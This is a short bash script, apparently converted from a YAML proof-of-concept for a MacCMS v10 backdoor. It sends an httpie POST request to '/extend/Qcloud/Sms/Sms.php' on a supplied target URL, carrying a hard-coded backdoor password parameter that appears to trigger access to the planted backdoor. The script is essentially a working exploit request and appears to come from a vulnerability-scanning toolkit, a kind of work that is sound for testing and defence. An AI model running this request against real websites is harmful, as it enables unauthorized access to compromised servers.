#!/bin/bash
# Converted from pocs\maccmsv10-backdoor.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/extend/Qcloud/Sms/Sms.php" "Content-Type:application/x-www-form-urlencoded" "getpwd=WorldFilledWithLove"
